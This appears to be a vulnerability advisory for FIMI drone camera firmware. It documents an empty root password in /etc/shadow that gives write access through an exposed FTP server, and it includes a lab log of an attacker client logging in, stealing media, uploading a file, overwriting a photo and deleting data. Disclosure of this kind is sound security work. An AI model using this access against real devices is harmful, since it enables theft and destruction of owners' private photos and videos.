# FIMI X8 Tele / Mini 3 / X8 Pro 2025 - Blank root password on the camera's FTP server

- **CVE ID**: pending
- **Vendor**: FIMI - https://www.fimi.com/ (download center: https://www.fimi.com/cn/download.html)
- **Affected**: FIMI X8 Tele camera firmware V1109D and Mini 3 camera firmware V1011B (`x8d_all_fw.bin`, SHA-256 `5ac46201a9e644e8b048006c1d426c5e4705c41f82e588f270910e5663fb6c03`); X8 Pro 2025 camera firmware V2005A (`x8d_all_fw.bin`, SHA-256 `2cc78ed485926a2f8e748ae20da6a128cc398a68fda75bfa82a25e2b489c095c`) - identical `/etc/shadow` and `/app/bin/wifi_service`
- **Class**: CWE-1391 Use of Weak Credentials
- **CVSS v3.1**: 8.8 AV:A/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H
- **Vendor contact**: support@fimi.com, 2026-12-19 (see the [index page](README.md#vendor-notification))

## Summary

`/etc/shadow` of the camera firmware contains

```
root:$6$kZOiX1vJ1cPLQ9X9$tOVj31T7yXhl1B1jCmnzznBv3YW1bSK9y16dAWHin0/evOSMs7AURmhvjrbYeW1Cd5TyIQjI8CLYHrZwi8IH7/:62:0:99999:7:::
```

which is the SHA-512 crypt (salt `kZOiX1vJ1cPLQ9X9`) of an **empty** password. The hash is identical in all three builds, so this is a firmware constant and not the state of an individual device.

`/app/bin/wifi_service` starts an FTP server in broadband Wi-Fi mode and when a USB network interface appears:

```sh
tcpsvd 0 21 ftpd -w /app/sd/DCIM &
```

BusyBox `ftpd` (v1.34.1, without `-A`) requires a system account, but the only account is root with no password. The result is an FTP server on all interfaces, with write access, that accepts `root` with an empty password and exposes `/app/sd/DCIM` - the directory holding the drone's photos and videos.

## Evidence (lab run)

Vendor `tcpsvd`, `ftpd`, `busybox`, `/etc/passwd` and `/etc/shadow` from the firmware, started with the vendor's own `wifi_service start_ftp`; a Python `ftplib` client acted as the attacker.

```
##### sample (unmodified)
   c77fcbc72a5dea8d7520d24f43c5e043d55f967bd04063b153314c3c3cd65fb2  /sb/app/bin/wifi_service
   f36cbee56facb4837f57136f5afa44dd4cf6570d57339e291a2c0a2977f9cb57  /sb/bin/busybox
   /etc/passwd : root:x:0:0::/root:/bin/sh
   /etc/shadow : root:$6$kZOiX1vJ1cPLQ9X9$tOVj31T7yXhl1B1jCmnzznBv3YW1bSK9y16dA...
##### service
   LISTEN 00000000:0015
   process:  25 root   tcpsvd 0 21 ftpd -w /app/sd/DCIM
##### attacker view: FTP client, root + empty password
   banner: 220 Operation successful
   [0] login(root, empty password) -> 230 Operation successful
   [1] list -> ['100DRONE', 'DSC_0001.JPG']
   [2] download camera photo -> content: camera-private-photo-7f3a9c
   [3] download camera video -> content: camera-private-video
   [4] upload ATTACKER_DROP.bin -> OK
   [5] overwrite camera photo DSC_0001.JPG -> OK
   [6] delete camera video and directory -> OK
##### camera storage afterwards (/app/sd/DCIM)
   uid=0 gid=0 ATTACKER_DROP.bin
   uid=0 gid=0 DSC_0001.JPG
   DSC_0001.JPG now contains: TAMPERED-BY-ATTACKER
   100DRONE directory now contains: []
```

Password verification with `passlib` (self-tested against known plaintexts): the `/etc/shadow` hash verifies for the empty string.

## Reachability

The service listens on `0.0.0.0:21`. It is started automatically in broadband Wi-Fi mode and when a USB network interface appears, and it can also be started remotely through the unauthenticated control channel ([finding 1](01-fmlink-udp-missing-authentication.md)). The Wi-Fi network uses a hard-coded passphrase ([finding 3](03-wifi-hardcoded-passphrase.md)).

## Remediation

Lock the root account in production builds and do not run an FTP server that relies on a system account; restrict media export to an authenticated application session without write access, bound to the paired peer only.
